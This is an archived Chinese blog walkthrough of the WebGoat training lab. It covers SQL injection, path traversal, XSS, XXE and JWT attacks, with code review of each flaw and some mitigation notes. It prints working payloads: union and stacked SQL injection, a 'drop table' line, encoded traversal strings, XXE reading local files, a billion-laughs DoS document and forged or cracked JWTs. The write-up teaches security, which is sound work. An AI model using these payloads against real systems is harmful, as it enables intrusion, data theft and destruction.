---
title: webGoat打靶日记
author: symv1a,symv1a@163.com
blog_name: symv1a
blog_url: https://symya.github.io/
source_url: https://symya.github.io/post/webgoat-target-diary-z9ga45.html
published_at: '2025-04-06'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- java
- 打靶
summary: webGoat打靶日记前言 只是单纯打靶场的可以直接使用docker部署，如果目的是代码审计的话，环境搭建参考drun1baby师傅的blog：一文解决搭建WebGoat的所有问题 | Drunkbaby’s Blog (drun1baby.top)
  使用docker部署拉取镜像 1234docker search w...
license: 版权归原作者所有
content_hash: sha256:2e1dc9ea4e58fca4179f85dc1eee76c728b5ef332657c33e3f5db7e8d0c78693
---

> **原文标题**：webGoat打靶日记
> **作者 / 博客**：symv1a,symv1a@163.com（[symv1a](https://symya.github.io/)）
> **原文链接**：<https://symya.github.io/post/webgoat-target-diary-z9ga45.html>
> **发布日期**：2025-04-06 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

---

只是单纯打靶场的可以直接使用docker部署，如果目的是代码审计的话，环境搭建参考drun1baby师傅的blog：
[一文解决搭建WebGoat的所有问题 | Drunkbaby’s Blog (drun1baby.top)](https://drun1baby.top/2022/03/05/%E4%B8%80%E6%96%87%E8%A7%A3%E5%86%B3%E6%90%AD%E5%BB%BAWebGoat%E7%9A%84%E6%89%80%E6%9C%89%E9%97%AE%E9%A2%98/#%E4%B8%80%E6%96%87%E8%A7%A3%E5%86%B3%E6%90%AD%E5%BB%BAWebGoat%E7%9A%84%E6%89%80%E6%9C%89%E9%97%AE%E9%A2%98)

使用docker部署
拉取镜像

```shell
docker search webgoat
docker pull webgoat/webgoat-8.0:v8.1.0
docker pull webgoat/webwolf:v8.1.0
docker pull webgoat/goatandwolf:v8.1.0
```

运行容器

```shell
docker run -d -p 8888:8888 -p 8081:8080 -p 9090:9090 webgoat/goatandwolf:v8.1.0
```

测试是否成功，访问靶场`http://ip:8888`​
​

![image.png](./images/01.webp)

成功。其中webgoat:v8.1.0所对应的java版本为jdk11.0.1

---

笔者选择的是源码部署，webgoat使用mvn进行构建，因此只需要配置好mvn配置，就可以自动的对所需的依赖进行安装了。
环境：

```
windows11
idea2024
WebGoat2023.4
jdk17
maven3.9.8
```

改maven的settings.xml，改源为阿里云的。

```
<mirror>
  <id>alimaven</id>
  <name>aliyun maven</name>
  <url>http://maven.aliyun.com/nexus/content/groups/public/</url>
  <mirrorOf>central</mirrorOf>
</mirror>
```

改webgoat项目的pom.xml文件
​

![image.png](./images/02.webp)

刷新maven开始安装。安装完毕后发现还有依赖没法安装，比如“dependency-check-maven”，注释掉即可。
最后双击shift，查找startwebgoat，运行即可启动项目。
参考：[0-webgoat源码部署和调试 - 知乎 (zhihu.com)](https://zhuanlan.zhihu.com/p/648213382)

# General

---

都是一些基础的东西，就不在赘述了。

## Crypto Basics lesson 6

题目给了一个rsa的私钥，要求我们算出

1. rsa密钥的模数
2. 使用该密钥计算签名

使用openssl工具，使用私钥算公钥

```shell
openssl rsa -in test.key -pubout > test.pub
```

然后使用公钥算公钥的modulus

```
openssl rsa -in test.pub -pubin -modulus -noout
```

最后使用公钥的modulus获取私钥的签名

```shell
echo -n "<s上方获取的modulus>" | openssl dgst -sign test.key -s
ha256 -out sign.sha256
```

然后将sign.sha256文件进行base64编码

```shell
openssl enc -base64 -in sign.sha256 -out sign.sha256.base64
```

# (A3)Injection

---

## SQL Injection (intro)

### lesson2 select

直接查询即可

```sql
select department from Employees where first_name = 'Bob' and last_name = 'Franco' ;
```

**代码审计**
​

![image.png](./images/03.webp)

- 创建了一个 `Statement` 对象，并指定了 `TYPE_SCROLL_INSENSITIVE`（对底层数据变换不敏感 ）和 `CONCUR_READ_ONLY` （只读）作为查询的类型和并发控制。
- statement.executeQuery(query)，直接执行传入的query。没有任何过滤。

### lesson3 update

DML commands are used for storing, retrieving, modifying, and deleting data.
DML 命令用于存储、检索、修改和删除数据。

```
SELECT
INSERT
UPDATE
DELETE
```

题目要求：尝试将 Tobi Barnett 的部门更改为“销售”

UPDATE语法

```sql
UPDATE <tablename> SET <column> = '' WHERE ...
```

payload

```sql
UPDATE Employees SET department = 'Sales' WHERE first_name = 'Tobi' AND last_name = 'Barnett';
```

**代码审计**
​

![image.png](./images/04.webp)

- 和上题类似，没什么好说的

### lesson4 alter

DDL commands are used for creating, modifying, and dropping the structure of database objects.
DDL 命令用于创建、修改和删除数据库对象的结构

```
CREATE
ALTER
DROP
```

题目要求：在表 “employees ”中添加列 “phone”（varchar(20)）

ALTER语法

```sql
ALTER TABLE <tablename> ADD <columnname> <columnType>
```

payload

```sql
ALTER TABLE employees ADD phone varchar(20);
```

**代码审计**
​

![image.png](./images/05.webp)

- 和上题类似，没什么好说的

### lesson5 grant

DCL commands are used for providing security to database objects.
DCL 命令用于为数据库对象提供安全保护。

```
GRANT   授权
REVOKE  取消授权
```

题目要求：尝试授予用户组 “UnauthorizedUser ”更改表的权限

GRANT语法

```sql
GRANT <权限> ON <TABLE_NAME> TO <USER>;
```

payload

```sql
GRANT ALL ON grant_rights TO unauthorized_user;
```

**代码审计**
​

![image.png](./images/06.webp)

- `connection.createStatement(ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_UPDATABLE))`创建了一个`Statement` 对象，类型为 `TYPE_SCROLL_INSENSITIVE`，允许滚动 `ResultSet`，并使用 `CONCUR_UPDATABLE`，表示可以更新结果集。
- `statement.executeQuery(query);`也是输入直接用与sql执行。
- `checkSolution` 函数使用了 `PreparedStatement`，对 `TABLE_NAME` 和 `GRANTEE` 参数进行绑定

### lesson9 万能密码

题目直接告诉我们查询语句，万能密码
payload

```
Smith’ or ‘1’=’1
```

### lesson10 数字型注入

测试后发现

```
 unknown token: in statement [SELECT * From user_data WHERE Login_Count = ? and userid= 111u2018]
```

存在数字型注入的地方在`User_Id`
payload

```
1
1 or 1=1
```

**代码审计**

```
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```

### lesson11 String SQL injection

![image.png](./images/07.webp)

根据题意，The system requires the employees to use a unique *authentication TAN* to view their data.则漏洞点更可能在auth_tan处。

```
"SELECT * FROM employees WHERE last_name = '" + name + "' AND auth_tan = '" + auth_tan + "'";
```

简化一下：

```
SELECT * FROM employees WHERE last_name = 'xxx' AND auth_tan = 'xxx';
```

构造payload

```sql
SELECT * FROM employees WHERE last_name = '123' AND auth_tan = '123' or '1' = '1';
```

即为：

```
123
123' or '1' = '1
```

**代码审计**
​

![](./images/08.webp)

### lesson12 SQL query chaining

其实就是堆叠注入。
​

![image.png](./images/09.webp)

和上题一样，简化后的：

```
SELECT * FROM employees WHERE last_name = 'xxx' AND auth_tan = 'xxx';
```

构造payload

```sql
SELECT * FROM employees WHERE last_name = 'xxx' AND auth_tan = '1';update employees set SALARY = 1000000000 where LAST_NAME = 'Smith';
```

即：

```
1';update employees set SALARY = 1000000000 where LAST_NAME = 'Smith
```

这里刚好最后是个分号，也可以写成这样，把sql语句后面部分注释掉。

```sql
SELECT * FROM employees WHERE last_name = 'xxx' AND auth_tan = '1';update employees set SALARY = 1000000000 where LAST_NAME = 'Smith--+';
```

**代码审计**
与上题一致

### lesson13 Compromising Availability

破坏可用性，删库呗
​

![image.png](./images/10.webp)

poyload

```
1';drop table access_log; --+
```

至此，该部分通关

## SQL Injection (advanced)

**特殊符号**
注释符

```
/* */          are inline comments
-- , #          are line comments
```

堆叠注入

```
;  执行多条语句
```

连接符

```
',+,||         allows string concatenation
Char()         strings without quotes

Example: SELECT * FROM users WHERE name = '+char(27) OR 1=1
```

**联合查询注入**

```
-1' order by 3 --+
-1' union select 1,2,3 from xxx --+
```

判断列数的其他方法：通过 UNION SELECT NULL 来判断列数

```sql
' UNION SELECT NULL --
' UNION SELECT NULL,NULL --
' UNION SELECT NULL,NULL,NULL --
```

- 特别需要注意的：在 Oracle 数据库中，需要改为

```sql
UNION SELECT NULL FROM DUAL --
```

**Joins**

```sql
SELECT * FROM user_data INNER JOIN user_data_tan ON user_data.userid=user_data_tan.userid;
```

### lesson3

两个任务：

- Retrieve all data from the table
- What is Dave’s password?

![image.png](./images/11.webp)

有很多方法可以解，根据报错得到sql语句

```sql
 SELECT * FROM user_data WHERE last_name = '1';
```

方法1：堆叠注入
构造payload

```sql
 SELECT * FROM user_data WHERE last_name = '1';select * from user_system_data--+';
```

即

```
1';select * from user_system_data--+
```

方法2：联合查询注入
构造payload，由于不在同一个表中，所以使用`order by`探测是没有必要的。而题目恰好给了我们列数，user_system_data 有4列：userid， user_name, password, cookie，需要将其补齐到7列，和user_data一致。
user_system_data ：userid， user_name, password, cookie
user_data：USERID, FIRST_NAME, LAST_NAME, CC_NUMBER, CC_TYPE, COOKIE, LOGIN_COUNT
构造payload

```sql
 SELECT * FROM user_data WHERE last_name = '1'union select userid, user_name,password,null,null,cookie,null from user_system_data--+';
```

即

```
1' union select userid, user_name,password,null,null,cookie,null from user_system_data--+
```

**代码审计**
​

![image.png](./images/12.webp)

- 多了个check，是否使用union，还是没有对sql语句做处理。

### lesson4 Blind SQL injection

盲注，无回显。但可以通过true 或 false 的信息，或者给出延时的信息，或者一些其他的信息(比如报错)来判断。

**布尔盲注**
判断注入点

```
1' and 1=1 // 页面返回有数据
1' and 1=2 // 页面返回无数据
```

判断字段数

```
1' order by 2 -- // 页面返回有数据
1' order by 3 –- // 页面返回无数据
判断出当前页面字段数为 2
```

**时间盲注**
判断是否存在时间盲注

```
1' and sleep(5)--
```

### lesson 5 login

Goal: Can you log in as Tom?

界面中有 Login 与 Register 两个界面，我们依次寻找注入点
最后发现注入点在Register界面的username处。
原因是我注册的用户为`11`​，当我的输入为`11' or '1' = '1`​时，我得到的回显应该为xxx注册成功之类的，但我得到的是`User 111' or '1' = '1 already exists please try to register with a different username.`​说明存在SQL注入，且语句被解析。
​

![image.png](./images/13.webp)

思路：爆表，爆库，爆列最后爆值
爆表，构造payload

```sql
 SELECT * FROM xxx WHERE xxx = '1' or substring(select schema_name from information_schema.schemata limit 0,1),1,1) = 'a';--+';
```

- 需要改动 substring 的数值，例如，爆出第一位之后，需要改变payload 为 substring(语句,2,1) 用来爆破第二位。
  爆表

```
1'+or+substring(select+schema_name+from+information_schema.schemata+limit+0,1),1,1)='a';--+
```

爆列

```
1'+or+substring(select+column_name+from+information_schema.columns+where table_name='<table_name>' limit 0, 1), 1, 1)='a';--+
```

爆数据

```
tom' and substring(password,1,1)='a
```

注意burpsuite设置一下延时

**代码审计**

![image.png](./images/14.webp)

- 只存在3个参数，checkArguments函数只存在3个参数，username_reg, email_reg, password_reg
- sql查询语句查的是 username_reg，
- 判断条件为if (username_reg.contains(“tom’”))

## SQL Injection (mitigation)

SQL注入的基本防御手段

### Immutable Queries不可变查询

Static Queries静态查询

```sql
String query = "SELECT * FROM products";
String query = "SELECT * FROM users WHERE user = '" + session.getAttribute("UserID") + "'";
```

Parameterized Queries参数化查询

```sql
String query = "SELECT * FROM users WHERE last_name = ?";
PreparedStatement statement = connection.prepareStatement(query);
statement.setString(1, accountName);
ResultSet results = statement.executeQuery();
```

### Stored Procedures存储过程

Only if stored procedure does not generate dynamic SQL仅在存储过程不生成动态 SQL 的情况下使用。

### lesson5 Writing safe code

![image.png](./images/15.webp)

### lesson9 Input validation alone is not enough!

```sql
1';select/**/*/**/from/**/user_system_data--/**/ss
```

### lesson10

```sql
1'/**/union/**/selselectect/**/1,user_name,password,'1','2','3',4/**/frfromom/**/user_system_data--+
```

## Path traversal

### lesson2 uploading files

目录穿越
​

![image.png](./images/16.webp)

**代码审计**

![image.png](./images/17.webp)

- 注意uploadedFile和fullName，其中`@RequestParam("uploadedFile") MultipartFile file`。**MultipartFile**是 Spring 框架提供的一个接口，用于表示处理文件上传的对象。此处是将其作为 `MultipartFile` 对象传递给控制器方法中的 `file` 参数。
- `fullName`是文件名
- `return super.execute(file, fullName);`调用了父类的execute()方法，我们来看看父类是怎么写的

![image.png](./images/18.webp)

- 先判断是否传入文件
- 然后调用`cleanupAndCreateDirectoryForUser()`，该方法规定了目录 /PathTraversal/UserName
- 然后直接createNewFfile()

```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
```

### lesson3 uploading files fix

双写绕过

```
fullname = ....//
```

**代码审计**
​

![image.png](./images/19.webp)

- 依旧是继承`ProfileUploadBase`类，waf加在了对`fullname`的处理上，将`../`替换为`""`。

双写绕过即可。

### lesson4 uploadedFileRemoveUserInput

漏洞点在filename中
​

![image.png](./images/20.webp)

代码审计
​

![image.png](./images/21.webp)

### lesson5 ProfileUploadRetrieval

> Path traversals are not limited to file uploads; when retrieving files, it can be the case that a path traversal is possible to retrieve other files from the system. In this assignment, try to find a file called `path-traversal-secret.jpg`
> 路径遍历并不局限于文件上传；在检索文件时，路径遍历也可以检索系统中的其他文件。在本作业中，请尝试查找名为 path-traversal-secret.jpg 的文件。

没思路，审代码

![image.png](./images/21.webp)

- 过滤掉了`..`和`/`
- 需要以get的形式传入一个名为id的参数
- 拼接`.jpg`

url编码一下即可绕过

```
../    ->   %2e%2e%2f
```

![image.png](./images/22.webp)

最终payload

```
%2e%2e%2f%2e%2e%2fpath-traversal-secret
```

![image.png](./images/23.webp)

### lesson7 ProfileZipSlip

**代码审计**
​

![image.png](./images/24.webp)

- 一定要传zip文件

然后调用`processZipUpload()`​创建一个临时目录，再调用`cleanupAndCreateDirectoryForUser()`​，然后是对文件的复制和解压缩
​

![image.png](./images/25.webp)

- 上传的 zip 文件被保存到临时目录。
- 然后通过 `ZipFile` 类来读取 zip 文件并提取其中的内容。
- 对每一个 zip 条目，创建相应的文件并将条目的内容写入到该文件。
  也就是说解析了文件夹下的文件内容

答案在lesson 8

## Cross Site Scripting

---

### lesson 2 What is XSS?

- The cookies should be the same on each tab.

### lesson 7

在field1处，payload

```html
<script>alert('111')</script>
```

**代码审计**
​

![image.png](./images/26.webp)

只有field1是直接拼接上去的

### lesson 10 Identify potential for DOM-Based XSS

题目中说：So, what is the route for the test code that stayed in the app during production? To answer this question, you have to check the JavaScript source.

所以直接进入代码审计步骤。
DOM 型 XSS 全部都是由前端进行触发的，所以这里审的是前端代码即可。

F12全局搜索和test或者route有关的js路由，发现`GoatRouter.js`​
​

![image.png](./images/27.png)

找到testRoute方法
​

![image.png](./images/28.webp)

按照mvc的规范找testHandler方法
​

![image.png](./images/29.webp)

然后找`showTestParam`​方法
​

![image.png](./images/30.webp)

这里没做任何处理，直接拼接，存在xss漏洞

题目提示：

> Your objective is to find the route and exploit it. First though, what is the base route? As an example, look at the URL for this lesson …​it should look something like /WebGoat/start.mvc#lesson/CrossSiteScripting.lesson/9. The ‘base route’ in this case is: **start.mvc#lesson/** The **CrossSiteScripting.lesson/9** after that are parameters that are processed by the JavaScript route handler.您的目标是找到路由并加以利用。首先，基本路由是什么？举个例子，看看本课的 URL……它应该是 /WebGoat/start.mvc#lesson/CrossSiteScripting.lesson/9。这里的 “基本路由 ”是：start.mvc#lesson/ 后面的 CrossSiteScripting.lesson/9 是 JavaScript 路由处理程序要处理的参数。

那么可以得出，本题答案为：

```
start.mvc#test
# 注意去掉`/`
```

攻击的payload可以写成

```
/start.mvc#test/<script>alert("111")</script>

# url_encode
start.mvc#test/%3Cscript%3Ealert(%22111%22)%3C%2Fscript%3E
```

**代码审计后端**

![image.png](./images/30.webp)

### lesson 11 Try It! DOM-Based XSS

![image.png](./images/31.webp)

# (A5) Security Misconfiguration

---

## XXE

---

### lesson4

---

![image.png](./images/32.webp)

提交，发现抓到了以POST的方式提交的，请求地址为`/WebGoat/xxe/simple`的包，内容是一个标准的XML。并且输入内容可控
伪造一下，成功读取/etc/passwd文件
在java中file可以直接列目录，payload如下：

```
<?xml version="1.0"?>
<!DOCTYPE any[<!ENTITY text SYSTEM "file:///">]>
<comment>  <text>&text;</text></comment>
```

![image.png](./images/33.webp)

**代码审计**
createNewComment()方法
​

![image.png](./images/34.webp)

- 将post请求的内容赋值给了commentStr变量
- ​`var comment = comments.parseXml(commentStr);`​使用`comments.parseXml`处理完后赋值给comment实例
- ​`comments.addComment(comment, false);`​添加评论
  跳转到`Comments.parseXml()`​
  ​

  ![image.png](./images/35.webp)
- ​**​`JAXBContext`​**​ 是 Java 中用于管理 Java 对象和 XML 数据之间映射的类。它是 **Java Architecture for XML Binding (JAXB)** 的一部分，提供了从 Java 对象生成 XML 或从 XML 数据创建 Java 对象的功能。

  - **对象到 XML 的绑定（Marshaller）：** 将 Java 对象转换为 XML 表示。
  - **XML 到对象的绑定（Unmarshaller）：** 将 XML 数据解析并绑定到 Java 对象。
  - **元数据管理：** 管理绑定操作所需的上下文，包括类信息和配置信息。
- 从 Java 11 开始，JAXB 被移除出 JDK，需要手动添加依赖

![image.png](./images/36.webp)

**当把 XML 格式的字符串传递给 Unmarshaller 接口转变成 Java 对象时，会解析一遍 XML，如果传入的值可控就会导致 XXE 注入攻击。**

### lesson 7 Modern REST framework

---

In modern REST frameworks the server might be able to accept data formats that you as a developer did not think about. So this might result in JSON endpoints being vulnerable to XXE attacks.
在现代 REST 框架中，服务器可能会接受您作为开发人员没有考虑到的数据格式。因此，这可能导致 JSON 端点容易受到 XXE 攻击。
Again same exercise but try to perform the same XML injection as we did in the first assignment.
再次进行相同的练习，但尝试执行与第一次作业中相同的 XML 注入。

先来了解一下REST

> REST全称是Representational State Transfer，中文意思是表述（编者注：通常译为表征）性状态转移。REST指的是一组架构约束条件和原则。”如果一个架构符合REST的约束条件和原则，我们就称它为RESTful架构。
>
> REST资源的表述：
> 例如文本资源可以采用html、xml、json等格式，图片可以使用PNG或JPG展现出来。
> 资源的表述包括数据和描述数据的元数据，例如，HTTP头”Content-Type” 就是这样一个元数据属性。

[RESTful 架构详解 | 菜鸟教程](https://www.runoob.com/w3cnote/restful-architecture.html)
[一文彻底弄懂REST API - 知乎](https://zhuanlan.zhihu.com/p/536437382)

回到题目本身，抓包发现
​

![image.png](./images/37.webp)

此处资源的表述：`Content-Type: application/json`​，对应解析的内容为json格式
修改一下，使得其能解析xml
​

![image.png](./images/38.webp)

lesson8中有详细的解决方案

### lesson9 XXE DOS attack

---

With the same XXE attack we can perform a DOS service attack towards the server. An example of such an attack is:

```
<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ELEMENT lolz (#PCDATA)>
 <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
 <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
 <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
 <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
 <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
 <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<lolz>&lol9;</lolz>
```

当 XML 解析器加载此文档时，会发现它包含一个根元素 “lolz”，其中包含文本“&lol9;”。然而，“&lol9; ”是一个已定义的实体，可扩展为一个包含十个“&lol8; ”字符串的字符串。每个“&lol8; ”字符串都是一个定义实体，可扩展为十个“&lol7; ”字符串，依此类推。处理完所有实体扩展后，这一小块（< 1 KB）XML 实际上将占用近 3 gigabytes 的内存。

### lesson 11 Blind XXE assignment

---

在webwolf中上传一个`attack.dtd`文件

```
<?xml version='1.0' ?>
<!DOCTYPE any[<!ENTITY secret SYSTEM 'file:///C:\Users\11111/.webgoat-2023.4//XXE/11111111/secret.txt'>]>
```

抓包，构造payload

```
<?xml version="1.0"?>
<!DOCTYPE convert [
<!ENTITY % remote SYSTEM "http://localhost:9090/files/11111111/attack.dtd">
%remote;
]>
<comment>  <text>123 &secret;</text></comment>
```

返回 WebGoat 并发表评论

代码层面上：
​

![image.png](./images/39.webp)

和lesson7是一样的

# (A7) Identity & Auth Failure

---

## Authentication Bypasses

---

![image.png](./images/40.webp)

### 2FA Password Reset

---

根据抓到的路由找源代码
​

![image.png](./images/41.webp)

**代码审计**
直接看`AttackResult`​
​

![image.png](./images/42.webp)

看`verifyAccount()`​
​

![image.png](./images/43.webp)

几个检查机制：

- 检查提交问题数量是否匹配
- secQuestion0的值和取到的值相同`equals(secQuestionStore.get(verifyUserId).get("secQuestion0")))`​,secQuestion1也是一样
  看看那个值是怎么定义的
  ​

  ![image.png](./images/44.webp)

  即检查机制为：
- 检查提交问题数量是否匹配
- “secQuestion0”的值为”Dr. Watson”
- “secQuestion1”的值为”Baker Street”
  相等的情况下就会被`didUserLikelylCheat()`​拦住
  ​

  ![image.png](./images/45.webp)

  ​`didUserLikelylCheat()`​
  ​

  ![image.png](./images/46.webp)

但如果我们从`submittedQuestions.containsKey("secQuestion0"`​条件入手，使其为false，则会跳过一整个if语句
​

![image.png](./images/47.webp)

那么检查机制就变为：

- 检查提交问题数量是否匹配
  具体payload如下：
  ​

  ![image.png](./images/48.webp)

  将`secQuestion0`​写为`secQuestion011`​,`secQuestion1`​写为`secQuestion111`

> 感觉这题纯考逻辑…

## Insecure Login

---

![image.png](./images/49.webp)

log in 后拦截到明文传输的账密，然后改包，传上去即可
​

![image.png](./images/50.webp)

## JWT tokens

---

**结构：**

- 头
- 声明
- 签名
  ​

  ![image.png](./images/51.webp)

### lesson 3 Decoding a JWT token

---

jwt.io或者是cyberchef都可以一把梭
​

![image.png](./images/52.webp)

### lesson 5 JWT伪造

---

![image.png](./images/53.webp)

**代码审计**
​`JWTVotesEndpoint.java`​文件
​

![image.png](./images/54.webp)

- 只判断claims中admin的值

lesson6是答案
注意！在没有密钥的情况下直接对cliams进行修改，签名会失效
We can change the `admin` claim to `false` but then signature will become invalid. How do we end up with a valid signature? Looking at the [RFC specification](https://tools.ietf.org/html/rfc7519#section-6.1) `alg: none` is a valid choice and gives an unsecured JWT. Let’s change our token:我们可以将管理员声明改为 false，但这样签名就会失效。我们如何才能获得有效的签名呢？根据 RFC 规范，“无”（alg: none）是一个有效的选择，它提供的是一个不安全的 JWT。让我们改变我们的标记：直接去掉签名

### lesson 7 Code review

---

![image.png](./images/55.webp)

比较一下
​

![image.png](./images/56.webp)

> parseClaimsJws和parse的区别
> parseClaimsJws:会自动校验签名的合法性
> parse:提供一个通用的接口，可以解析 JWT 的任何部分，包括签名无效的情况

答案很明显
1 ， 2

### JWT cracking JWT 爆破

---

With the HMAC with SHA-2 Functions you use a secret key to sign and verify the token. Once we figure out this key we can create a new token and sign it. So it is very important the key is strong enough so a brute force or dictionary attack is not feasible. Once you have a token you can start an offline brute force or dictionary attack.使用带有 SHA-2 函数的 HMAC，您可以使用密钥来签署和验证令牌。一旦我们知道了这个密钥，就可以创建一个新的令牌并对其进行签名。因此，密钥必须足够强大，这样暴力或字典攻击就不可行了。一旦有了令牌，就可以开始离线暴力或字典攻击。
​

![image.png](./images/57.webp)

![image.png](./images/58.webp)

密钥为victory
打印当前时间

```
python -c "import time;print(time.time())"
```

修改时间戳，把时间间隙改大一点
​

![image.png](./images/59.webp)

再结合密钥重新生成jwt

**代码审计**
密钥从这里随机挑选
​

![image.png](./images/60.webp)

![image.png](./images/61.webp)

- parseClaimsJws(token) 要验证签名

### Refreshing a token刷新令牌

---

> token类型分为两种：access token 和 refreshing token
> refreshing token 的存在是为了避免多次验证access token

题目要求：Can you find a way to order the books but let **Tom** pay for them?
先看日志

![image.png](http://127.0.0.1:58788/assets/network-asset-202411211443135-20250406213535-ggv47hp.png)

找到失效的token，然后对时间戳进行修改，无果
发现日志中存在”POST /JWT/refresh/login HTTP/1.1” 200”, 尝试访问，回显400
checkout中也没有access_token等信息。
那我们先去审一下源码叭………………………

**代码审计**
对于`/JWT/refresh/login`路由而言

![image.png](./images/62.webp)

- 账号密码以json对象的形式传入。没有以json对象传入，则直接返回`ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();`。
- 账密为`jerry:bm5nhSkxCXZkKRy4`则`createNewTokens(user)`
  `createNewTokens()`逻辑如下

  ![image.png](./images/63.webp)
- 创建access_token和refresh
  再看`/JWT/refresh/checkout`路由

  ![image.png](./images/64.webp)
- 接收一个 `Authorization` 头中的 JWT，验证其有效性并解析。
- 检查用户是否为 `"Tom"`。
- 检查 JWT 是否使用了不安全的 `alg` 算法（如 `"none"`）
  `/JWT/refresh/newToken`路由

  ![image.png](./images/65.webp)
- 当 user 与 refreshToken 都存在，JWT 成功被 Refresh

注意！此处只验证了是否存在， 没有验证对应的对象，所以可以存在下方使用a用户的refresh_token刷新b用户的access_token的漏洞

**回到题目本身**
再次看这道题的时候，发现再HTTP history中，我们曾经捉到了这样的包

![image.png](./images/66.webp)

是jerry的记录，response中存在jerry的access_token和refresh_token

在log中发现tom的access_token

根据题意猜测，那应该是使用tom的access_token和jerry的refresh_token来更新tom的access_token

在`/WebGoat/JWT/refresh/newToken`路由刷新access_token，注意`refresh_token`只能使用一次。
改Authorization头为Tom的access_token，使用jerry的refresh_token作为refresh_token

![image.png](./images/67.webp)

然后改`checkout`的包，使用`tom`的`access_token`
注意：这个包中本身就存在`Authorization`头

![image.png](./images/68.webp)

over

### Final challenge

---

![image.png](./images/69.webp)

题意大概是：用jerry的账户，delete tom的账户

点击delete抓包，接口为`/WebGoat/JWT/final/delete?token=`
从这里可以截获到jerry的jwt，解码发现：

![image.png](./images/70.webp)

多了个`kid`即`Key ID`
详情见：[What’s the meaning of the “kid” claim in a JWT token? - Stack Overflow ~ JWT 标记中的 “kid”（孩子）声称是什么意思？- Stack Overflow](https://stackoverflow.com/questions/43867440/whats-the-meaning-of-the-kid-claim-in-a-jwt-token)

> hit: Using a SQL injection you might be able to manipulate the key to something you know and create a new token.

改一下jwt

![image.png](./images/71.webp)

其中：

- `bXlfa2V5`是`my_key`的base64加密
- `SALARIES`是已知的随机表
- iat和exp改时间戳，用python打印一个即可
- 改 “username”: “Tom”
- key用my_key

发包

![image.png](./images/72.webp)

**代码审计**
两个路由，`/JWT/final/follow/{user}`,点关注的，没什么用。我们来看另一个路由`/JWT/final/delete`

```java
@PostMapping("/JWT/final/delete")
public @ResponseBody AttackResult resetVotes(@RequestParam("token") String token) {
  if (StringUtils.isEmpty(token)) {
    return failed(this).feedback("jwt-invalid-token").build();
  } else {
    try {
      final String[] errorMessage = {null};
      Jwt jwt =
          Jwts.parser()
              .setSigningKeyResolver(
                  new SigningKeyResolverAdapter() {
                    @Override
                    public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
                      final String kid = (String) header.get("kid");
                      try (var connection = dataSource.getConnection()) {
                        ResultSet rs =
                            connection
                                .createStatement()
                                .executeQuery(
                                    "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
                        while (rs.next()) {
                          return TextCodec.BASE64.decode(rs.getString(1));
                        }
                      } catch (SQLException e) {
                        errorMessage[0] = e.getMessage();
                      }
                      return null;
                    }
                  })
              .parseClaimsJws(token);
      if (errorMessage[0] != null) {
        return failed(this).output(errorMessage[0]).build();
      }
      Claims claims = (Claims) jwt.getBody();
      String username = (String) claims.get("username");
      if ("Jerry".equals(username)) {
        return failed(this).feedback("jwt-final-jerry-account").build();
      }
      if ("Tom".equals(username)) {
        return success(this).build();
      } else {
        return failed(this).feedback("jwt-final-not-tom").build();
      }
    } catch (JwtException e) {
      return failed(this).feedback("jwt-invalid-token").output(e.toString()).build();
    }
  }
}
```

发现这里存在一个sql查询，由于其直接拼接，存在sql注入。然后将查询到的值返回给rs
然后返回一个base64解码的rs.getString(1)

所以上方payload需要base64加密，拿出来详细讲讲

上方payload拼接进sql语句中如下：

```sql
SELECT key FROM jwt_keys WHERE id = '111' UNION SELECT 'bXlfa2V5' FROM SALARIES --'
```

查询结果返回了 `bXlfa2V5`，被视为有效的密钥

> **​`UNION SELECT`​** 是 SQL 中的一个操作符
>
> - 合并的结果集会同时包含前一个查询和后一个查询的结果。
> - 如果第一个查询没有结果，而第二个查询有结果，那么返回的就只有第二个查询的结果。

然后使用了`parseClaimsJws(token)`，无法构造 `{"alg":"none"}` 来绕过

对jwt中其他内容的验证只剩下：

![image.png](./images/73.webp)

### Best practices最佳实践

---

Some best practices when working with JWT:使用 JWT 时的一些最佳实践：

- Fix the algorithm, do not allow a client to switch the algorithm.固定算法，不允许客户端切换算法。
- Make sure you use an appropriate key length when using a symmetric key for signing the token.使用对称密钥签署令牌时，确保使用适当的密钥长度。
- Make sure the claims added to the token do not contain personal information. If you need to add more information opt for encrypting the token as well.确保添加到令牌的声明不包含个人信息。如果需要添加更多信息，请选择对令牌进行加密。
- Add sufficient test cases to your project to verify invalid tokens actually do not work. Integration with a third party to check your token does not mean you do not have test your application at all.在项目中添加足够的测试用例，以验证无效令牌实际上不起作用。与第三方集成以检查您的令牌并不意味着您完全不需要测试您的应用程序。
- Take a look at the best practices mentioned in <https://tools.ietf.org/html/rfc8725#section-2>请参阅 <https://tools.ietf.org/html/rfc8725#section-2> 中提到的最佳实践。

## Password reset

---

> 大多都是逻辑洞

### lesson 2

---

测试webWolf 是否能正常使用

